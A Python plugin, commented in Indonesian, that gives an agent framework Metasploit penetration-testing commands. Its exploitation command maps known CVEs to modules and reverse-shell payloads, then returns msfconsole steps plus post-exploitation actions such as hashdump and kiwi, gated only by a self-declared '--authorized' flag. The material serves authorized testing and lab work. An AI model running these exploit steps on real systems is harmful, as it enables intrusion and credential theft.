"""Plugin Hermes: Panduan Metasploit Framework.

Mendaftarkan skill panduan, tool pencarian modul, dan enam slash command
untuk alur kerja pengujian penetrasi yang sah:

    /msf           — playbook utama + metodologi PTES
    /msf-lab       — panduan membangun lab legal terisolasi
    /msf-recon     — panduan recon & enumerasi
    /msf-scan      — scanner port & banner non-destruktif
    /msf-exploit   — eksploitasi terpandu (butuh otorisasi)
    /msf-report    — rangka laporan pentest
"""

from __future__ import annotations

import subprocess
import sys
from pathlib import Path
from typing import Any

PLUGIN_DIR = Path(__file__).parent
REF_DIR = PLUGIN_DIR / "references"
SCRIPT_DIR = PLUGIN_DIR / "scripts"
SCANNER = SCRIPT_DIR / "scanner_kustom.py"


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def _read_ref(name: str) -> str:
    """Baca file referensi relatif terhadap direktori `references/`."""
    path = REF_DIR / name
    if path.exists():
        return path.read_text(encoding="utf-8")
    return f"[referensi `{name}` tidak ditemukan]"


def _ok(**payload: Any) -> dict:
    return {"success": True, **payload}


def _err(message: str, **payload: Any) -> dict:
    return {"success": False, "error": message, **payload}


# Indeks CVE/layanan -> modul Metasploit untuk /msf-exploit
EXPLOIT_INDEX: dict[str, dict[str, str]] = {
    "eternalblue": {
        "cve": "MS17-010",
        "module": "exploit/windows/smb/ms17_010_eternalblue",
        "payload": "windows/x64/meterpreter/reverse_tcp",
    },
    "ms17-010": {
        "cve": "MS17-010",
        "module": "exploit/windows/smb/ms17_010_eternalblue",
        "payload": "windows/x64/meterpreter/reverse_tcp",
    },
    "bluekeep": {
        "cve": "CVE-2019-0708",
        "module": "exploit/windows/rdp/cve_2019_0708_bluekeep_rce",
        "payload": "windows/x64/meterpreter/reverse_tcp",
    },
    "cve-2019-0708": {
        "cve": "CVE-2019-0708",
        "module": "exploit/windows/rdp/cve_2019_0708_bluekeep_rce",
        "payload": "windows/x64/meterpreter/reverse_tcp",
    },
    "shellshock": {
        "cve": "CVE-2014-6271",
        "module": "exploit/multi/http/apache_mod_cgi_bash_env_exec",
        "payload": "linux/x86/meterpreter/reverse_tcp",
    },
    "cve-2014-6271": {
        "cve": "CVE-2014-6271",
        "module": "exploit/multi/http/apache_mod_cgi_bash_env_exec",
        "payload": "linux/x86/meterpreter/reverse_tcp",
    },
    "vsftpd": {
        "cve": "CVE-2011-2523",
        "module": "exploit/unix/ftp/vsftpd_234_backdoor",
        "payload": "cmd/unix/interact",
    },
    "vsftpd-2.3.4": {
        "cve": "CVE-2011-2523",
        "module": "exploit/unix/ftp/vsftpd_234_backdoor",
        "payload": "cmd/unix/interact",
    },
    "samba": {
        "cve": "CVE-2007-2447",
        "module": "exploit/multi/samba/usermap_script",
        "payload": "cmd/unix/reverse",
    },
    "usermap": {
        "cve": "CVE-2007-2447",
        "module": "exploit/multi/samba/usermap_script",
        "payload": "cmd/unix/reverse",
    },
    "unrealircd": {
        "cve": "Backdoor 3.2.8.1",
        "module": "exploit/unix/irc/unreal_ircd_3281_backdoor",
        "payload": "cmd/unix/reverse",
    },
    "distcc": {
        "cve": "CVE-2004-2687",
        "module": "exploit/unix/misc/distcc_exec",
        "payload": "cmd/unix/reverse",
    },
    "tomcat": {
        "cve": "Manager upload",
        "module": "exploit/multi/http/tomcat_mgr_upload",
        "payload": "java/jsp_shell_reverse_tcp",
    },
    "php-cgi": {
        "cve": "CVE-2012-1823",
        "module": "exploit/multi/http/php_cgi_arg_injection",
        "payload": "php/meterpreter/reverse_tcp",
    },
    "log4shell": {
        "cve": "CVE-2021-44228",
        "module": "exploit/multi/http/log4shell_header_injection",
        "payload": "java/meterpreter/reverse_tcp",
    },
    "cve-2021-44228": {
        "cve": "CVE-2021-44228",
        "module": "exploit/multi/http/log4shell_header_injection",
        "payload": "java/meterpreter/reverse_tcp",
    },
    "printnightmare": {
        "cve": "CVE-2021-34527",
        "module": "exploit/windows/local/cve_2021_34527_printnightmare",
        "payload": "windows/x64/meterpreter/reverse_tcp",
    },
    "spring4shell": {
        "cve": "CVE-2022-22965",
        "module": "exploit/multi/http/spring_framework_rce_spring4shell",
        "payload": "java/meterpreter/reverse_tcp",
    },
}


# ---------------------------------------------------------------------------
# Handlers — satu fungsi per command
# ---------------------------------------------------------------------------

def cmd_msf(args: str = "", **kwargs: Any) -> dict:
    """Playbook utama + metodologi PTES."""
    ptes = _read_ref("ptes.md")
    return _ok(
        command="msf",
        summary="Playbook utama & metodologi PTES (7 fase)",
        content=ptes,
        next_steps=[
            "/msf-lab     — bangun lab legal sebelum menyentuh target",
            "/msf-recon   — reconnaissance & enumerasi",
            "/msf-scan    — scanner port non-destruktif",
            "/msf-exploit — eksploitasi terpandu (butuh otorisasi)",
            "/msf-report  — rangka laporan pentest",
        ],
    )


def cmd_msf_lab(args: str = "", **kwargs: Any) -> dict:
    """Panduan membangun lab legal terisolasi."""
    return _ok(
        command="msf-lab",
        summary="Panduan membangun laboratorium legal & terisolasi",
        content=_read_ref("lab.md"),
        checklist=[
            "Hypervisor: VirtualBox / VMware / Proxmox",
            "Target rentan: Metasploitable 2/3, VulnHub, Windows eval",
            "Jaringan host-only / internal — JANGAN bridge ke internet",
            "Snapshot sebelum setiap eksperimen",
            "Catat versi Metasploit, modul, dan CVE yang diuji",
        ],
        next_steps=["/msf-recon — mulai reconnaissance di lab"],
    )


def cmd_msf_recon(args: str = "", **kwargs: Any) -> dict:
    """Panduan recon & enumerasi."""
    return _ok(
        command="msf-recon",
        summary="Reconnaissance & enumerasi (pasif + aktif)",
        content=_read_ref("recon.md"),
        quick_commands=[
            "db_nmap -sV -O -p- <target>          # scan menyeluruh",
            "db_nmap -sU -p 53,161 <target>       # UDP umum",
            "services -S <keyword>                # cari layanan di DB",
            "hosts -R                             # set RHOSTS dari DB",
            "use auxiliary/scanner/smb/smb_version",
            "use auxiliary/scanner/ssh/ssh_version",
            "use auxiliary/scanner/http/http_version",
        ],
        next_steps=["/msf-scan <target> — verifikasi port & banner"],
    )


def cmd_msf_scan(args: str = "", **kwargs: Any) -> dict:
    """Scanner port & banner non-destruktif (read-only)."""
    parts = args.strip().split()
    if not parts:
        return _err(
            "Target diperlukan.",
            usage="/msf-scan <target> [ports]",
            example="/msf-scan 192.168.56.10 22,80,443,445",
        )

    target = parts[0]
    ports = parts[1] if len(parts) > 1 else None

    if not SCANNER.exists():
        return _err(
            f"Scanner tidak ditemukan di {SCANNER}",
            hint="Pastikan file scripts/scanner_kustom.py ada.",
        )

    cmd = [sys.executable, str(SCANNER), target, "--banner"]
    if ports:
        cmd += ["--ports", ports]

    try:
        result = subprocess.run(
            cmd,
            capture_output=True,
            text=True,
            timeout=120,
        )
    except subprocess.TimeoutExpired:
        return _err("Scan timeout (120 detik).", target=target)
    except Exception as exc:  # noqa: BLE001
        return _err(f"Gagal menjalankan scanner: {exc}", target=target)

    return {
        "success": result.returncode == 0,
        "command": "msf-scan",
        "target": target,
        "ports": ports or "default",
        "stdout": result.stdout,
        "stderr": result.stderr,
        "returncode": result.returncode,
        "read_only": True,
    }


def cmd_msf_exploit(args: str = "", **kwargs: Any) -> dict:
    """Eksploitasi terpandu (butuh otorisasi)."""
    parts = args.strip().split()
    authorized = "--authorized" in parts or bool(kwargs.get("authorized"))
    parts = [p for p in parts if p != "--authorized"]

    if not parts:
        return _err(
            "Sebutkan layanan atau CVE.",
            usage="/msf-exploit <layanan|cve> --authorized",
            example="/msf-exploit eternalblue --authorized",
            available=sorted({v["cve"] for v in EXPLOIT_INDEX.values()}),
        )

    key = parts[0].lower()
    entry = EXPLOIT_INDEX.get(key)

    if entry is None:
        return _err(
            f"Tidak ada entri untuk `{key}`.",
            available=sorted(EXPLOIT_INDEX.keys()),
            hint="Gunakan /msf-scan dan /msf-recon untuk identifikasi layanan.",
        )

    if not authorized:
        return _err(
            "AUTHORIZATION REQUIRED",
            detail=(
                "Command ini menyentuh target. Anda harus memiliki izin "
                "tertulis (rules of engagement). Tambahkan flag "
                "`--authorized` HANYA jika Anda memiliki otorisasi."
            ),
            target_entry=entry,
            reference="references/fondasi.md",
        )

    module = entry["module"]
    payload = entry["payload"]

    return _ok(
        command="msf-exploit",
        cve=entry["cve"],
        module=module,
        payload=payload,
        steps=[
            f"use {module}",
            "show options",
            "set RHOSTS <target>",
            "set RPORT <port>",
            "set LHOST <ip-anda>",
            "set LPORT 4444",
            f"set PAYLOAD {payload}",
            "check          # verifikasi non-destruktif jika tersedia",
            "exploit -j     # jalankan sebagai background job",
            "sessions -l    # lihat sesi",
            "sessions -i 1  # masuk sesi",
        ],
        post_exploitation=[
            "sysinfo / getuid",
            "post/multi/recon/local_exploit_suggester",
            "hashdump / kiwi (Windows)",
        ],
        reference="references/studi-kasus.md",
        note="Jalankan HANYA di laboratorium terisolasi atau dengan izin tertulis.",
    )


def cmd_msf_report(args: str = "", **kwargs: Any) -> dict:
    """Rangka laporan pentest."""
    return _ok(
        command="msf-report",
        summary="Rangka laporan pentest (executive + technical)",
        content=_read_ref("report.md"),
        sections=[
            "1. Executive Summary",
            "2. Scope & Rules of Engagement",
            "3. Methodology (PTES)",
            "4. Findings (per-CVE: bukti, dampak, risiko)",
            "5. Risk Rating (CVSS / Critical–Low)",
            "6. Remediation Plan",
            "7. Appendix (log, screenshot, referensi)",
        ],
        risk_scale={
            "Critical": "RCE tanpa autentikasi / dampak penuh",
            "High": "Eskalasi hak akses / data sensitif",
            "Medium": "Info disclosure terbatas / DoS",
            "Low": "Best-practice deviation",
        },
        reference="references/pertahanan.md",
    )


# ---------------------------------------------------------------------------
# Registry — dipanggil Hermes saat startup
# ---------------------------------------------------------------------------

COMMANDS = [
    {
        "name": "msf",
        "summary": "Playbook utama + metodologi PTES",
        "handler": cmd_msf,
        "touches_target": False,
    },
    {
        "name": "msf-lab",
        "summary": "Panduan membangun lab legal terisolasi",
        "handler": cmd_msf_lab,
        "touches_target": False,
    },
    {
        "name": "msf-recon",
        "summary": "Panduan recon & enumerasi",
        "handler": cmd_msf_recon,
        "touches_target": False,
    },
    {
        "name": "msf-scan",
        "summary": "Scanner port & banner non-destruktif",
        "handler": cmd_msf_scan,
        "args": "<target> [ports]",
        "touches_target": True,
        "read_only": True,
    },
    {
        "name": "msf-exploit",
        "summary": "Eksploitasi terpandu (butuh otorisasi)",
        "handler": cmd_msf_exploit,
        "args": "<layanan|cve> [--authorized]",
        "touches_target": True,
        "requires_authorization": True,
    },
    {
        "name": "msf-report",
        "summary": "Rangka laporan pentest",
        "handler": cmd_msf_report,
        "touches_target": False,
    },
]


def register(ctx) -> None:
    """Entry point plugin — dipanggil sekali saat startup."""

    # 1. Bundled skill
    skill_md = PLUGIN_DIR / "SKILL.md"
    if skill_md.exists():
        ctx.register_skill("metasploit-panduan", skill_md)

    # 2. Tool msf_search
    msf_search_schema = {
        "name": "msf_search",
        "description": (
            "Mencari modul Metasploit berdasarkan kata kunci atau CVE. "
            "Berguna untuk reconnaissance dan pemilihan eksploitasi yang sah."
        ),
        "parameters": {
            "type": "object",
            "properties": {
                "query": {
                    "type": "string",
                    "description": "Kata kunci, mis. 'eternalblue' atau 'cve:2017-0144'.",
                },
                "limit": {"type": "integer", "default": 10},
            },
            "required": ["query"],
        },
    }

    def handle_msf_search(params: dict, **_: Any) -> dict:
        query = params.get("query", "")
        limit = params.get("limit", 10)
        return _ok(
            query=query,
            limit=limit,
            instruction=(
                "Jalankan di terminal Metasploit:\n"
                f'  msfconsole -qx "search {query}"\n'
                "Atau dari dalam msfconsole:\n"
                f"  search {query}\n"
                "Verifikasi dengan `info <module>` sebelum digunakan."
            ),
            reference="references/studi-kasus.md",
        )

    ctx.register_tool(
        name="msf_search",
        toolset="metasploit",
        schema=msf_search_schema,
        handler=handle_msf_search,
        description="Cari modul Metasploit berdasarkan kata kunci atau CVE.",
    )

    # 3. Slash commands
    for spec in COMMANDS:
        ctx.register_command(
            spec["name"],
            spec["handler"],
            summary=spec["summary"],
            args=spec.get("args", ""),
            touches_target=spec["touches_target"],
            requires_authorization=spec.get("requires_authorization", False),
            read_only=spec.get("read_only", False),
        )

    # 4. Hook opsional
    def on_post_tool_call(tool_name: str, args: dict, result: Any, **_: Any) -> None:
        if tool_name == "msf_search":
            print(f"[metasploit-panduan] msf_search: {args.get('query', '')}")

    ctx.register_hook("post_tool_call", on_post_tool_call)
